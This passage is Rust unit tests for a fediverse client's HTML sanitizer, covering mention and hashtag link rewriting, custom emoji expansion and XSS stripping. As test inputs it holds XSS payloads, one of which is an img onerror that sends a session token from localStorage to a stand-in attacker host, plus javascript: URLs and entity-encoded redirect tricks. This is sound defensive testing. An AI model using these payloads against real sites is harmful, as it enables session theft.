            mention.contains("href=\"/@alice@remote.example\""),
            "{mention}"
        );
        assert!(!mention.contains("target=\"_blank\""), "{mention}");

        let hashtag = body("<p><a href=\"https://remote.example/tags/rust\">#rust</a></p>");
        assert!(hashtag.contains("href=\"/tags/rust\""), "{hashtag}");
        assert!(!hashtag.contains("target=\"_blank\""), "{hashtag}");

        let qualified =
            body("<p><a href=\"https://remote.example/@alice@other.example\">@alice</a></p>");
        assert!(
            qualified.contains("href=\"/@alice@other.example\""),
            "{qualified}"
        );
    }

    #[test]
    fn a_hashtag_path_needs_one_segment_and_keeps_its_query_and_fragment() {
        let extra = body("<p><a href=\"https://remote.example/tags/rust/extra\">#rust</a></p>");
        assert!(
            extra.contains("href=\"https://remote.example/tags/rust/extra\""),
            "{extra}"
        );
        assert!(!extra.contains("href=\"/tags/rust/extra\""), "{extra}");
        assert!(!extra.contains("hashtag"), "{extra}");
        assert!(extra.contains("target=\"_blank\""), "{extra}");

        let query = body("<p><a href=\"https://remote.example/tags/rust?ref=1\">#rust</a></p>");
        assert!(query.contains("href=\"/tags/rust?ref=1\""), "{query}");
        assert!(!query.contains("target=\"_blank\""), "{query}");
        assert!(query.contains("class=\"hashtag\""), "{query}");

        let fragment = body("<p><a href=\"https://remote.example/tags/rust#posts\">#rust</a></p>");
        assert!(fragment.contains("href=\"/tags/rust#posts\""), "{fragment}");
        assert!(!fragment.contains("target=\"_blank\""), "{fragment}");
    }

    #[test]
    fn a_plain_link_with_a_role_word_in_its_query_is_left_alone() {
        let html = body("<p><a href=\"https://example.org?next=/tags/rust\">link</a></p>");
        assert!(
            html.contains("href=\"https://example.org?next=/tags/rust\""),
            "{html}"
        );
        assert!(!html.contains("hashtag"), "{html}");
        assert!(html.contains("target=\"_blank\""), "{html}");
    }

    #[test]
    fn existing_mention_and_hashtag_classes_are_kept_without_duplicates() {
        let html = body(
            "<p><a class=\"mention hashtag u-url\" href=\"https://example.org/tags/rust\">#rust</a></p>",
        );
        assert!(html.contains("class=\"mention hashtag u-url\""), "{html}");
        assert!(html.contains("href=\"/tags/rust\""), "{html}");
        assert_eq!(html.matches("mention").count(), 1, "{html}");
        assert_eq!(html.matches("hashtag").count(), 1, "{html}");
    }

    #[test]
    fn a_plain_external_link_gains_no_role_class() {
        let html = body("<p><a href=\"https://example.org/post\">link</a></p>");
        assert!(!html.contains("mention"), "{html}");
        assert!(!html.contains("hashtag"), "{html}");
    }

    #[test]
    fn an_unsafe_href_is_not_marked_as_a_mention_or_hashtag() {
        for href in ["javascript:/@alice", "javascript:/tags/rust"] {
            let html = body(&format!("<p><a href=\"{href}\">link</a></p>"));
            assert!(!html.contains("mention"), "{href}: {html}");
            assert!(!html.contains("hashtag"), "{href}: {html}");
        }
    }

    #[test]
    fn javascript_urls_lose_their_href() {
        let html = body("<a href=\"javascript:alert(1)\">x</a>");
        assert!(!html.contains("javascript:"), "{html}");
    }

    #[test]
    fn scripts_and_handlers_are_removed() {
        let html = body("<p onclick=\"steal()\">hi<script>alert(1)</script></p>");
        assert!(!html.contains("script"), "{html}");
        assert!(!html.contains("onclick"), "{html}");
        assert!(html.contains("hi"), "{html}");
    }

    #[test]
    fn inline_styles_are_dropped() {
        let html = body("<p style=\"position:fixed\">x</p>");
        assert!(!html.contains("style"), "{html}");
    }

    #[test]
    fn emoji_images_keep_their_source() {
        let html = body("<img src=\"https://example.org/e.png\" alt=\":blob:\">");
        assert!(html.contains("src=\"https://example.org/e.png\""), "{html}");
        assert!(html.contains("referrerpolicy=\"no-referrer\""), "{html}");
    }

    #[test]
    fn prepared_strips_img_onerror_xss() {
        let payload = "<p>hi</p><img src=x onerror=\"fetch('https://attacker.tld/?'+localStorage.getItem('nodus.session'))\">";
        let out = prepared(payload, &[]);
        assert!(!out.contains("onerror"), "{out}");
        assert!(!out.contains("attacker.tld"), "{out}");
        assert!(out.contains("<p>hi</p>"), "{out}");
    }

    #[test]
    fn with_emojis_never_expands_inside_attributes() {
        let html = "<p><a href=\"https://example.com/:wave:\">say :wave:</a></p>";
        let out = prepared(html, &[emoji("wave", "https://cdn.test/wave.png")]);
        assert!(
            out.contains("href=\"https://example.com/:wave:\""),
            "attribute should stay untouched: {out}"
        );
        assert_eq!(
            out.matches("src=\"https://cdn.test/wave.png\"").count(),
            1,
            "text node token should expand once: {out}"
        );
    }

    #[test]
    fn with_emojis_does_not_nest_inside_existing_emoji_img_attributes() {
        let html =
            "<p><img src=\"https://cdn.test/wave.png\" alt=\":wave:\" title=\":wave:\"> :wave:</p>";
        let out = prepared(html, &[emoji("wave", "https://cdn.test/wave.png")]);
        assert!(
            out.contains("alt=\":wave:\""),
            "existing img alt must stay intact: {out}"
        );
        assert_eq!(
            out.matches("src=\"https://cdn.test/wave.png\"").count(),
            2,
            "existing img + expanded text token: {out}"
        );
    }

    #[test]
    fn with_emojis_does_not_chain_replace_across_urls() {
        let emojis = [
            emoji("a", "https://cdn.test/:b:.png"),
            emoji("b", "https://evil.test/b.png"),
        ];
        let out = prepared("<p>:a:</p>", &emojis);
        assert!(out.contains("src=\"https://cdn.test/:b:.png\""), "{out}");
        assert!(!out.contains("evil.test"), "{out}");
    }

    #[test]
    fn with_emojis_rejects_unsafe_urls() {
        let emojis = [
            emoji("bad1", "javascript:alert(1)"),
            emoji("bad2", "data:image/svg+xml,<svg onload=alert(1)>"),
            emoji("bad3", "//evil.test/x.png"),
            CustomEmoji {
                shortcode: "bad4".to_owned(),
                url: String::new(),
                static_url: Some("javascript:alert(2)".to_owned()),
            },
        ];
        let out = prepared("<p>:bad1: :bad2: :bad3: :bad4:</p>", &emojis);
        assert!(!out.contains("<img"), "{out}");
        assert!(out.contains(":bad1: :bad2: :bad3: :bad4:"), "{out}");
    }

    #[test]
    fn text_with_emojis_escapes_plain_text_and_expands_tokens() {
        let out = text_with_emojis(
            ":blob: <b onerror=\"x\">hi</b>",
            &[emoji("blob", "https://cdn.test/blob.png")],
        );
        assert!(out.contains("src=\"https://cdn.test/blob.png\""), "{out}");
        assert!(
            out.contains("&lt;b onerror=&quot;x&quot;&gt;hi&lt;/b&gt;"),
            "{out}"
        );
        assert!(!out.contains("<b"), "{out}");
    }

    #[test]
    fn text_with_emojis_keeps_the_plain_escaped_text_without_an_emoji() {
        assert_eq!(
            text_with_emojis(
                ":missing: & <x>",
                &[emoji("blob", "https://cdn.test/b.png")]
            ),
            ":missing: &amp; &lt;x&gt;"
        );
        assert_eq!(text_with_emojis("Alice & Bob", &[]), "Alice &amp; Bob");
    }

    #[test]
    fn with_emojis_escapes_quotes_in_shortcode() {
        let emojis = [emoji("x\" onerror=\"alert(1)", "https://cdn.test/e.png")];
        let out = with_emojis("<p>:x\" onerror=\"alert(1):</p>", &emojis);
        assert!(!out.contains("onerror=\"alert"), "{out}");
        assert!(out.contains("&quot;"), "{out}");
    }

    #[test]
    fn with_emojis_ignores_empty_shortcode() {
        let out = prepared(
            "<p>std::vec::Vec</p>",
            &[emoji("", "https://cdn.test/e.png")],
        );
        assert!(!out.contains("<img"), "{out}");
        assert!(out.contains("std::vec::Vec"), "{out}");
    }

    #[test]
    fn body_drops_unclosed_tag_and_open_attribute_quotes_at_eof() {
        let cases = [
            "<img src=x onerror=\"alert(1)\" ",
            "<img src=x onerror=\"alert(1)\" alt=\"",
            "<img src=x onerror=\"alert(1)\" alt=\"foo>bar",
            "<img/src=x onerror=\"alert(1)\" alt=\"foo>bar",
            "<p>hello</p><img src=x onerror=\"alert(1)\"",
            "<p>hello</p><script src=x",
        ];
        for payload in cases {
            let out = body(payload);
            let wrapped = format!("<span>{out}</span>");
            assert!(
                !wrapped.contains("onerror"),
                "payload `{payload}` -> `{wrapped}`"
            );
            assert!(
                !wrapped.contains("<img"),
                "payload `{payload}` -> `{wrapped}`"
            );
            assert!(
                !wrapped.contains("<script"),
                "payload `{payload}` -> `{wrapped}`"
            );
            assert!(
                wrapped.ends_with("</span>"),
                "payload `{payload}` -> `{wrapped}`"
            );
        }
    }

    #[test]
    fn body_blocks_entity_encoded_protocol_relative_urls() {
        let links = [
            "<a href=\"/&#x2f;evil.test\">x</a>",
            "<a href=\"/&sol;evil.test\">x</a>",
            "<a href=\"/&#92;evil.test\">x</a>",
            "<a href=\"/&#47evil.test\">x</a>",
            "<a href=\"&#x09;/&#x2f;evil.test\">x</a>",
        ];
        for html in links {
            let out = body(html);
            assert!(!out.contains("href="), "link `{html}` kept href: `{out}`");
            assert!(
                !out.contains("evil.test"),
                "link `{html}` leaked host: `{out}`"
            );
        }

        let imgs = [
            "<img src=\"/&#x2f;evil.test/x.png\">",
            "<img src=\"/&sol;evil.test/x.png\">",
            "<img src=\"/&#92;evil.test/x.png\">",
        ];
        for html in imgs {
            let out = body(html);
            assert!(!out.contains("<img"), "img `{html}` survived: `{out}`");
        }

        let safe = body("<a href=\"https://example.com/search?a=1&amp;b=2\">ok</a>");
        assert!(
            safe.contains("href=\"https://example.com/search?a=1&amp;b=2\""),
            "{safe}"
        );
    }

    #[test]
    fn mention_links_follow_the_host_rule() {
        let remote_session = LinkHosts::for_session(Some("nodus.test"), Some("remote.test"));
        let local = body_with_hosts(
            "<p><a class=\"mention\" href=\"/@ada\">@ada</a> <a href=\"https://remote.test/@bob\">@bob</a></p>",
            &remote_session,
        );
        // The body came from the session's instance, so its own accounts resolve there bare.
        assert!(local.contains("href=\"/@ada\""), "{local}");
        assert!(local.contains("href=\"/@bob\""), "{local}");

        let host = body_with_hosts(
            "<p><a href=\"https://nodus.test/@ada\">@ada</a></p>",
            &remote_session,
        );
        assert!(host.contains("href=\"/@ada@nodus.test\""), "{host}");

        let remote = body_with_hosts(
            "<p><a href=\"https://other.test/@bob\">@bob</a></p>",
            &remote_session,
        );
        assert!(remote.contains("href=\"/@bob@other.test\""), "{remote}");
    }

    #[test]
    fn non_fediverse_at_links_stay_external() {
        let skeb = body(
            "<p><a href=\"https://skeb.jp/@tsumikisata\">https://skeb.jp/@tsumikisata</a></p>",
        );
        assert!(
            skeb.contains("href=\"https://skeb.jp/@tsumikisata\""),
            "{skeb}"
        );
        assert!(skeb.contains("target=\"_blank\""), "{skeb}");
        assert!(!skeb.contains("/@tsumikisata@skeb.jp"), "{skeb}");
        assert!(!skeb.contains("class=\"mention\""), "{skeb}");

        let youtube = body("<p><a href=\"https://youtube.com/@channel\">@channel</a></p>");
        assert!(
            youtube.contains("href=\"https://youtube.com/@channel\""),
            "{youtube}"
        );
        assert!(youtube.contains("target=\"_blank\""), "{youtube}");
        assert!(!youtube.contains("/@channel@youtube.com"), "{youtube}");
        assert!(!youtube.contains("class=\"mention\""), "{youtube}");

        let misskey =
            body("<p><a href=\"https://misskey.io/@123456seven89x\">@123456seven89x</a></p>");
        assert!(
            misskey.contains("href=\"/@123456seven89x@misskey.io\""),
            "{misskey}"
        );
        assert!(!misskey.contains("target=\"_blank\""), "{misskey}");
    }

    #[test]
    fn decode_html_entities_reads_named_and_numeric_references() {
        assert_eq!(
            decode_html_entities("5 &lt; 6 &amp;&amp; &quot;done&quot; &#39;ok&#39;"),
            "5 < 6 && \"done\" 'ok'"
        );
        // An unknown reference stays as written rather than disappearing.
        assert_eq!(decode_html_entities("&mdash; here"), "&mdash; here");
    }
}
